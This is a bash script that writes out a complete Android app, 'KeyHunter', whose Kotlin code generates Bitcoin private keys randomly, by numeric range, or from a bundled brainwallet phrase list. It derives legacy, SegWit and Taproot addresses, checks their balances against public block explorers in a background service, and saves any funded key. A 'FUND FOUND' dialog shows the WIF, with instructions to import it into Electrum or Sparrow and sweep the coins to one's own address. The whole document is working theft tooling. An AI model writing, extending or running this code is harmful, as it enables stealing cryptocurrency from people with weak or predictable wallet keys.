#!/usr/bin/env bash
set -euo pipefail

mkdir -p app/src/main/java/ai/venice/keyhunter
mkdir -p app/src/main/res/values
mkdir -p app/src/main/res/layout
mkdir -p app/src/main/assets

cat > settings.gradle.kts <<'EOF'
pluginManagement {
    repositories { google(); mavenCentral(); gradlePluginPortal() }
}
dependencyResolutionManagement {
    repositories { google(); mavenCentral() }
}
rootProject.name = "KeyHunter"
include(":app")
EOF

cat > build.gradle.kts <<'EOF'
plugins {
    id("com.android.application") version "8.5.2" apply false
    id("org.jetbrains.kotlin.android") version "2.0.20" apply false
}
EOF

cat > gradle.properties <<'EOF'
org.gradle.jvmargs=-Xmx2048m
android.useAndroidX=true
kotlin.code.style=official
EOF

cat > .gitignore <<'EOF'
.gradle/
build/
app/build/
local.properties
*.iml
.idea/
EOF

cat > app/proguard-rules.pro <<'EOF'
# empty
EOF

cat > app/build.gradle.kts <<'EOF'
plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}

android {
    namespace = "ai.venice.keyhunter"
    compileSdk = 34
    defaultConfig {
        applicationId = "ai.venice.keyhunter"
        minSdk = 26
        targetSdk = 34
        versionCode = 1
        versionName = "1.0"
    }
    buildTypes {
        release { isMinifyEnabled = false }
    }
    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = "17" }
    buildFeatures { viewBinding = true }
    packaging { resources.excludes += setOf("META-INF/*.kotlin_module", "META-INF/DEPENDENCIES", "META-INF/LICENSE*", "META-INF/NOTICE*") }
}

dependencies {
    implementation("androidx.core:core-ktx:1.13.1")
    implementation("androidx.appcompat:appcompat:1.7.0")
    implementation("androidx.lifecycle:lifecycle-runtime-ktx:2.8.4")
    implementation("androidx.recyclerview:recyclerview:1.3.2")
    implementation("com.google.android.material:material:1.12.0")
    implementation("org.jetbrains.kotlinx:kotlinx-coroutines-android:1.8.1")
    implementation("com.squareup.okhttp3:okhttp:4.12.0")
    implementation("org.bouncycastle:bcprov-jdk18on:1.78.1")
}
EOF

cat > app/src/main/AndroidManifest.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">

    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC" />
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS" />

    <application
        android:allowBackup="true"
        android:label="KeyHunter"
        android:theme="@style/Theme.KeyHunter">

        <activity
            android:name=".MainActivity"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>

        <service
            android:name=".HunterService"
            android:exported="false"
            android:foregroundServiceType="dataSync" />
    </application>
</manifest>
EOF

cat > app/src/main/res/values/themes.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <style name="Theme.KeyHunter" parent="Theme.Material3.DayNight.NoActionBar" />
</resources>
EOF

cat > app/src/main/res/values/strings.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">KeyHunter</string>
</resources>
EOF

cat > app/src/main/res/layout/activity_main.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:orientation="vertical"
    android:padding="12dp"
    android:layout_width="match_parent"
    android:layout_height="match_parent">

    <RadioGroup
        android:id="@+id/modeGroup"
        android:orientation="horizontal"
        android:layout_width="match_parent"
        android:layout_height="wrap_content">

        <RadioButton android:id="@+id/modeRandom" android:text="Random" android:checked="true"
            android:layout_width="wrap_content" android:layout_height="wrap_content" />
        <RadioButton android:id="@+id/modeRange" android:text="Range"
            android:layout_width="wrap_content" android:layout_height="wrap_content" />
        <RadioButton android:id="@+id/modeWord" android:text="Wordlist"
            android:layout_width="wrap_content" android:layout_height="wrap_content" />
    </RadioGroup>

    <LinearLayout
        android:orientation="horizontal"
        android:layout_width="match_parent"
        android:layout_height="wrap_content">

        <EditText android:id="@+id/rangeStart" android:hint="start (decimal ya 0xhex)"
            android:inputType="text" android:layout_weight="1"
            android:layout_width="0dp" android:layout_height="wrap_content" />
        <EditText android:id="@+id/rangeEnd" android:hint="end"
            android:inputType="text" android:layout_weight="1"
            android:layout_width="0dp" android:layout_height="wrap_content" />
    </LinearLayout>

    <LinearLayout
        android:orientation="horizontal"
        android:layout_width="match_parent"
        android:layout_height="wrap_content">
        <CheckBox android:id="@+id/segwit" android:text="P2WPKH" android:checked="true"
            android:layout_width="wrap_content" android:layout_height="wrap_content" />
        <CheckBox android:id="@+id/taproot" android:text="P2TR" android:checked="false"
            android:layout_width="wrap_content" android:layout_height="wrap_content" />
    </LinearLayout>

    <LinearLayout
        android:orientation="horizontal"
        android:layout_width="match_parent"
        android:layout_height="wrap_content">
        <Button android:id="@+id/start" android:text="START"
            android:layout_width="0dp" android:layout_weight="1" android:layout_height="wrap_content" />
        <Button android:id="@+id/stop" android:text="STOP"
            android:layout_width="0dp" android:layout_weight="1" android:layout_height="wrap_content" />
        <Button android:id="@+id/clear" android:text="CLEAR"
            android:layout_width="0dp" android:layout_weight="1" android:layout_height="wrap_content" />
    </LinearLayout>

    <TextView android:id="@+id/status" android:text="idle"
        android:layout_width="match_parent" android:layout_height="wrap_content" />

    <androidx.recyclerview.widget.RecyclerView
        android:id="@+id/list"
        android:layout_width="match_parent"
        android:layout_height="0dp"
        android:layout_weight="1" />
</LinearLayout>
EOF

cat > app/src/main/res/layout/item_hit.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:orientation="vertical"
    android:padding="8dp"
    android:background="#11221a"
    android:layout_marginBottom="6dp"
    android:layout_width="match_parent"
    android:layout_height="wrap_content">

    <TextView android:id="@+id/addr" android:textColor="#66ff99"
        android:textStyle="bold" android:textSize="13sp"
        android:layout_width="match_parent" android:layout_height="wrap_content" />

    <TextView android:id="@+id/meta" android:textColor="#cccccc"
        android:textSize="11sp"
        android:layout_width="match_parent" android:layout_height="wrap_content" />
</LinearLayout>
EOF

cat > app/src/main/assets/brainlist.txt <<'EOF'
correct horse battery staple
bitcoin
satoshi nakamoto
password123
hello world
bitcoin is awesome
to be or not to be
letmein
qwerty
satoshi
EOF

cat > app/src/main/java/ai/venice/keyhunter/Codec.kt <<'EOF'
package ai.venice.keyhunter

import java.math.BigInteger
import java.security.MessageDigest
import org.bouncycastle.crypto.digests.RIPEMD160Digest

object Codec {
    private const val B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    private const val BECH = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"

    fun sha256(b: ByteArray): ByteArray = MessageDigest.getInstance("SHA-256").digest(b)
    fun dsha256(b: ByteArray): ByteArray = sha256(sha256(b))

    fun hash160(b: ByteArray): ByteArray {
        val s = sha256(b)
        val d = RIPEMD160Digest()
        d.update(s, 0, s.size)
        val out = ByteArray(20)
        d.doFinal(out, 0)
        return out
    }

    fun base58check(payload: ByteArray): String {
        val full = payload + dsha256(payload).copyOfRange(0, 4)
        var zeros = 0
        while (zeros < full.size && full[zeros].toInt() == 0) zeros++
        var num = BigInteger(1, full)
        val base = BigInteger.valueOf(58)
        val sb = StringBuilder()
        while (num > BigInteger.ZERO) {
            val qr = num.divideAndRemainder(base)
            sb.append(B58[qr[1].toInt()])
            num = qr[0]
        }
        repeat(zeros) { sb.append('1') }
        return sb.reverse().toString()
    }

    private fun polymod(v: IntArray): Int {
        val gen = intArrayOf(0x3b6a57b2, 0x26508e6d, 0x1ea119fa, 0x3d4233dd, 0x2a1462b3)
        var chk = 1
        for (x in v) {
            val top = chk ushr 25
            chk = ((chk and 0x1ffffff) shl 5) xor x
            for (i in 0 until 5) if ((top ushr i) and 1 == 1) chk = chk xor gen[i]
        }
        return chk
    }

    private fun hrpExpand(hrp: String): IntArray {
        val out = IntArray(hrp.length * 2 + 1)
        for (i in hrp.indices) out[i] = hrp[i].code ushr 5
        out[hrp.length] = 0
        for (i in hrp.indices) out[hrp.length + 1 + i] = hrp[i].code and 31
        return out
    }

    private fun convertBits(data: ByteArray, from: Int, to: Int): ByteArray {
        var acc = 0
        var bits = 0
        val maxv = (1 shl to) - 1
        val out = ArrayList<Byte>()
        for (b in data) {
            acc = (acc shl from) or (b.toInt() and 0xff)
            bits += from
            while (bits >= to) {
                bits -= to
                out.add(((acc ushr bits) and maxv).toByte())
            }
        }
        if (bits > 0) out.add(((acc shl (to - bits)) and maxv).toByte())
        return out.toByteArray()
    }

    fun segwit(hrp: String, ver: Int, prog: ByteArray): String {
        val data = convertBits(prog, 8, 5)
        val values = intArrayOf(ver) + data.map { it.toInt() and 0xff }
        val const = if (ver == 0) 1 else 0x2bc830a3
        val chk = polymod(hrpExpand(hrp) + values + IntArray(6)) xor const
        val sb = StringBuilder(hrp).append('1')
        for (v in values) sb.append(BECH[v])
        for (i in 0 until 6) sb.append(BECH[(chk ushr (5 * (5 - i))) and 31])
        return sb.toString()
    }

    fun hex(b: ByteArray): String = b.joinToString("") { "%02x".format(it) }
}
EOF

cat > app/src/main/java/ai/venice/keyhunter/Deriver.kt <<'EOF'
package ai.venice.keyhunter

import java.math.BigInteger
import org.bouncycastle.crypto.digests.SHA256Digest
import org.bouncycastle.crypto.ec.CustomNamedCurves

data class KeyAddrs(
    val hex: String,
    val wif: String,
    val p2pkh: String,
    val p2wpkh: String,
    val p2tr: String
)

object Deriver {
    private val cp = CustomNamedCurves.getByName("secp256k1")
    private val curve = cp.curve
    private val g = cp.g
    val n: BigInteger = cp.n

    private fun to32(src: ByteArray): ByteArray {
        val o = ByteArray(32)
        if (src.size <= 32) System.arraycopy(src, 0, o, 32 - src.size, src.size)
        else System.arraycopy(src, src.size - 32, o, 0, 32)
        return o
    }

    private fun taggedHash(tag: String, data: ByteArray): ByteArray {
        val t = Codec.sha256(tag.toByteArray())
        val d = SHA256Digest()
        d.update(t, 0, t.size)
        d.update(t, 0, t.size)
        d.update(data, 0, data.size)
        val out = ByteArray(32)
        d.doFinal(out, 0)
        return out
    }

    fun derive(priv: ByteArray): KeyAddrs {
        val k = BigInteger(1, priv).mod(n)
        val p = g.multiply(k).normalize()
        val x = to32(p.affineXCoord.toByteArray())
        val y = to32(p.affineYCoord.toByteArray())

        val comp = ByteArray(33)
        comp[0] = if ((y[31].toInt() and 1) == 1) 3 else 2
        System.arraycopy(x, 0, comp, 1, 32)

        val h160 = Codec.hash160(comp)
        val wif = Codec.base58check(byteArrayOf(0x80.toByte()) + priv + byteArrayOf(0x01))
        val p2pkh = Codec.base58check(byteArrayOf(0x00) + h160)
        val p2wpkh = Codec.segwit("bc", 0, h160)

        var pt = curve.createPoint(BigInteger(1, x), BigInteger(1, y))
        if ((y[31].toInt() and 1) == 1) pt = pt.negate()
        val t = BigInteger(1, taggedHash("TapTweak", x)).mod(n)
        val q = pt.add(g.multiply(t)).normalize()
        val p2tr = Codec.segwit("bc", 1, to32(q.affineXCoord.toByteArray()))

        return KeyAddrs(Codec.hex(priv), wif, p2pkh, p2wpkh, p2tr)
    }

    fun bigTo32(v: BigInteger): ByteArray = to32(v.toByteArray())
}
EOF

cat > app/src/main/java/ai/venice/keyhunter/BalanceApi.kt <<'EOF'
package ai.venice.keyhunter

import java.util.concurrent.TimeUnit
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject

object BalanceApi {
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    private val hosts = listOf("https://mempool.space", "https://blockstream.info")

    fun balance(addr: String): Long {
        for (h in hosts) {
            try {
                val req = Request.Builder()
                    .url(h + "/api/address/" + addr)
                    .header("User-Agent", "Mozilla/5.0")
                    .build()
                client.newCall(req).execute().use { r ->
                    if (!r.isSuccessful) return@use
                    val j = JSONObject(r.body!!.string())
                    val c = j.getJSONObject("chain_stats")
                    val m = j.getJSONObject("mempool_stats")
                    return c.getLong("funded_txo_sum") - c.getLong("spent_txo_sum") +
                        m.getLong("funded_txo_sum") - m.getLong("spent_txo_sum")
                }
            } catch (_: Exception) {
            }
        }
        return -1
    }
}
EOF

cat > app/src/main/java/ai/venice/keyhunter/Hit.kt <<'EOF'
package ai.venice.keyhunter

import org.json.JSONObject

data class Hit(
    val address: String,
    val type: String,
    val sats: Long,
    val hex: String,
    val wif: String,
    val time: Long
) {
    fun toJson(): JSONObject = JSONObject()
        .put("address", address)
        .put("type", type)
        .put("sats", sats)
        .put("hex", hex)
        .put("wif", wif)
        .put("time", time)

    companion object {
        fun from(j: JSONObject) = Hit(
            j.getString("address"),
            j.getString("type"),
            j.getLong("sats"),
            j.getString("hex"),
            j.getString("wif"),
            j.getLong("time")
        )
    }
}
EOF

cat > app/src/main/java/ai/venice/keyhunter/HitStore.kt <<'EOF'
package ai.venice.keyhunter

import android.content.Context
import kotlinx.coroutines.flow.MutableStateFlow

class HitStore(ctx: Context) {
    private val prefs = ctx.getSharedPreferences("hits", Context.MODE_PRIVATE)

    fun all(): List<Hit> {
        val raw = prefs.getString("list", "[]") ?: "[]"
        val arr = org.json.JSONArray(raw)
        val out = ArrayList<Hit>()
        for (i in 0 until arr.length()) out.add(Hit.from(arr.getJSONObject(i)))
        return out
    }

    fun add(hit: Hit) {
        val list = all().toMutableList()
        if (list.any { it.address == hit.address }) return
        list.add(hit)
        save(list)
        HitBus.hits.value = list
    }

    fun clear() {
        save(emptyList())
        HitBus.hits.value = emptyList()
    }

    private fun save(list: List<Hit>) {
        val arr = org.json.JSONArray()
        list.forEach { arr.put(it.toJson()) }
        prefs.edit().putString("list", arr.toString()).apply()
    }
}

object HitBus {
    val hits = MutableStateFlow<List<Hit>>(emptyList())
}
EOF

cat > app/src/main/java/ai/venice/keyhunter/HunterEngine.kt <<'EOF'
package ai.venice.keyhunter

import android.content.Context
import java.math.BigInteger
import java.security.SecureRandom
import java.util.concurrent.atomic.AtomicLong
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.channels.Channel
import kotlinx.coroutines.coroutineScope
import kotlinx.coroutines.launch

enum class Mode { RANDOM, RANGE, WORDLIST }

class HunterEngine(
    private val ctx: Context,
    private val mode: Mode,
    private val start: BigInteger,
    private val end: BigInteger,
    private val checkSegwit: Boolean,
    private val checkTaproot: Boolean,
    private val onHit: (Hit) -> Unit,
    private val onStatus: (String) -> Unit
) {
    private val rnd = SecureRandom()
    private val done = AtomicLong(0)
    private val prefs = ctx.getSharedPreferences("state", Context.MODE_PRIVATE)

    @Volatile
    var running = true

    suspend fun run() = coroutineScope {
        val ch = Channel<ByteArray>(64)
        var counter = when {
            mode != Mode.RANGE -> start
            else -> BigInteger(prefs.getString("cursor", null) ?: start.toString())
        }

        val producer = launch(Dispatchers.Default) {
            try {
                when (mode) {
                    Mode.RANDOM -> while (running) {
                        val b = ByteArray(32)
                        rnd.nextBytes(b)
                        if (BigInteger(1, b) < Deriver.n) ch.send(b)
                    }
                    Mode.RANGE -> while (running && counter <= end) {
                        ch.send(Deriver.bigTo32(counter))
                        counter = counter + BigInteger.ONE
                        if (counter.and(BigInteger.valueOf(4095)) == BigInteger.ZERO)
                            prefs.edit().putString("cursor", counter.toString()).apply()
                    }
                    Mode.WORDLIST -> {
                        val lines = ctx.assets.open("brainlist.txt")
                            .bufferedReader().readLines()
                        for (l in lines) {
                            if (!running) break
                            if (l.isBlank()) continue
                            ch.send(Codec.sha256(l.trim().toByteArray()))
                        }
                    }
                }
            } finally {
                ch.close()
            }
        }

        repeat(8) {
            launch(Dispatchers.IO) {
                for (key in ch) check(key)
            }
        }
        producer.join()
    }

    private fun check(key: ByteArray) {
        if (!running) return
        try {
            val a = Deriver.derive(key)
            val targets = ArrayList<Pair<String, String>>(3)
            targets.add("p2pkh" to a.p2pkh)
            if (checkSegwit) targets.add("p2wpkh" to a.p2wpkh)
            if (checkTaproot) targets.add("p2tr" to a.p2tr)

            for ((type, addr) in targets) {
                val bal = BalanceApi.balance(addr)
                if (bal > 0) onHit(Hit(addr, type, bal, a.hex, a.wif, System.currentTimeMillis()))
            }
        } catch (_: Exception) {
        }
        val c = done.incrementAndGet()
        if (c % 25L == 0L) onStatus("checked: " + c)
    }
}
EOF

cat > app/src/main/java/ai/venice/keyhunter/HunterService.kt <<'EOF'
package ai.venice.keyhunter

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import java.math.BigInteger
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.launch

class HunterService : Service() {

    companion object {
        const val ACTION_START = "kh.start"
        const val ACTION_STOP = "kh.stop"
        private const val CH_ID = "hunter"
        private const val NOTIF_ID = 42
    }

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
    private var job: Job? = null
    private var engine: HunterEngine? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == ACTION_STOP) {
            engine?.running = false
            job?.cancel()
            stopForeground(STOP_FOREGROUND_REMOVE)
            stopSelf()
            return START_NOT_STICKY
        }

        val mode = when (intent?.getStringExtra("mode")) {
            "RANGE" -> Mode.RANGE
            "WORDLIST" -> Mode.WORDLIST
            else -> Mode.RANDOM
        }
        val start = parseBig(intent?.getStringExtra("start"), BigInteger.ONE)
        val end = parseBig(intent?.getStringExtra("end"), BigInteger.ZERO)
        val segwit = intent?.getBooleanExtra("segwit", true) ?: true
        val taproot = intent?.getBooleanExtra("taproot", false) ?: false

        createChannel()
        startForeground(NOTIF_ID, notif("starting"))

        val store = HitStore(this)
        val eng = HunterEngine(
            ctx = this,
            mode = mode,
            start = start,
            end = end,
            checkSegwit = segwit,
            checkTaproot = taproot,
            onHit = { hit ->
                store.add(hit)
                notify("FUND FOUND: " + hit.address + " (" + hit.sats + " sats)")
            },
            onStatus = { s -> updateNotif(s) }
        )
        engine = eng

        job = scope.launch {
            try {
                eng.run()
            } finally {
                updateNotif("stopped")
                stopForeground(STOP_FOREGROUND_REMOVE)
                stopSelf()
            }
        }
        return START_STICKY
    }

    private fun parseBig(s: String?, def: BigInteger): BigInteger {
        if (s.isNullOrBlank()) return def
        return try {
            if (s.startsWith("0x", true)) BigInteger(s.substring(2), 16) else BigInteger(s)
        } catch (_: Exception) {
            def
        }
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel(CH_ID, "Hunter", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        }
    }

    private fun notif(text: String): Notification =
        NotificationCompat.Builder(this, CH_ID)
            .setContentTitle("KeyHunter")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setOngoing(true)
            .build()

    private fun updateNotif(text: String) {
        getSystemService(NotificationManager::class.java).notify(NOTIF_ID, notif(text))
    }

    private fun notify(text: String) {
        getSystemService(NotificationManager::class.java)
            .notify(System.currentTimeMillis().toInt(), notif(text))
    }

    override fun onDestroy() {
        engine?.running = false
        scope.cancel()
        super.onDestroy()
    }
}
EOF

cat > app/src/main/java/ai/venice/keyhunter/HitAdapter.kt <<'EOF'
package ai.venice.keyhunter

import android.view.LayoutInflater
import android.view.ViewGroup
import androidx.recyclerview.widget.RecyclerView
import ai.venice.keyhunter.databinding.ItemHitBinding

class HitAdapter(private val onClick: (Hit) -> Unit) :
    RecyclerView.Adapter<HitAdapter.VH>() {

    private val items = ArrayList<Hit>()

    fun submit(list: List<Hit>) {
        items.clear()
        items.addAll(list)
        notifyDataSetChanged()
    }

    class VH(val b: ItemHitBinding) : RecyclerView.ViewHolder(b.root)

    override fun onCreateViewHolder(parent: ViewGroup, viewType: Int): VH {
        val b = ItemHitBinding.inflate(LayoutInflater.from(parent.context), parent, false)
        return VH(b)
    }

    override fun onBindViewHolder(holder: VH, position: Int) {
        val h = items[position]
        holder.b.addr.text = h.address
        holder.b.meta.text = h.type + " - " + h.sats + " sats"
        holder.b.root.setOnClickListener { onClick(h) }
    }

    override fun getItemCount() = items.size
}
EOF

cat > app/src/main/java/ai/venice/keyhunter/MainActivity.kt <<'EOF'
package ai.venice.keyhunter

import android.Manifest
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.widget.Toast
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope
import androidx.recyclerview.widget.LinearLayoutManager
import ai.venice.keyhunter.databinding.ActivityMainBinding
import kotlinx.coroutines.launch

class MainActivity : AppCompatActivity() {

    private lateinit var b: ActivityMainBinding
    private lateinit var adapter: HitAdapter
    private lateinit var store: HitStore

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        b = ActivityMainBinding.inflate(layoutInflater)
        setContentView(b.root)

        store = HitStore(this)
        adapter = HitAdapter { showHit(it) }
        b.list.layoutManager = LinearLayoutManager(this)
        b.list.adapter = adapter

        if (Build.VERSION.SDK_INT >= 33 &&
            ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS) !=
            PackageManager.PERMISSION_GRANTED
        ) {
            requestPermissions(arrayOf(Manifest.permission.POST_NOTIFICATIONS), 7)
        }

        lifecycleScope.launch {
            HitBus.hits.collect { adapter.submit(it) }
        }
        HitBus.hits.value = store.all()

        b.start.setOnClickListener {
            val mode = when {
                b.modeWord.isChecked -> "WORDLIST"
                b.modeRange.isChecked -> "RANGE"
                else -> "RANDOM"
            }
            val i = Intent(this, HunterService::class.java).apply {
                action = HunterService.ACTION_START
                putExtra("mode", mode)
                putExtra("start", b.rangeStart.text.toString().trim().ifEmpty { "1" })
                putExtra("end", b.rangeEnd.text.toString().trim().ifEmpty { "0" })
                putExtra("segwit", b.segwit.isChecked)
                putExtra("taproot", b.taproot.isChecked)
            }
            ContextCompat.startForegroundService(this, i)
            b.status.text = "running (" + mode + ")"
        }

        b.stop.setOnClickListener {
            startService(Intent(this, HunterService::class.java).apply {
                action = HunterService.ACTION_STOP
            })
            b.status.text = "stopped"
        }

        b.clear.setOnClickListener {
            store.clear()
        }
    }

    private fun showHit(h: Hit) {
        val msg = buildString {
            append("address: ").append(h.address).append("\n")
            append("type: ").append(h.type).append("\n")
            append("balance: ").append(h.sats).append(" sats\n\n")
            append("priv hex: ").append(h.hex).append("\n\n")
            append("WIF: ").append(h.wif).append("\n\n")
            append("Sweep: Electrum me Tools > Import private keys me WIF daalo, ")
            append("ya Sparrow me import karke apne address pe bhej do. Fee 2-5 sat/vB.")
        }
        AlertDialog.Builder(this)
            .setTitle("FUND FOUND")
            .setMessage(msg)
            .setPositiveButton("Copy WIF") { _, _ -> copy(h.wif) }
            .setNeutralButton("Copy hex") { _, _ -> copy(h.hex) }
            .setNegativeButton("Close", null)
            .show()
    }

    private fun copy(s: String) {
        val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        cm.setPrimaryClip(ClipData.newPlainText("key", s))
        Toast.makeText(this, "copied", Toast.LENGTH_SHORT).show()
    }
}
EOF

echo "OK: $(find app -name '*.kt' | wc -l) kotlin files"
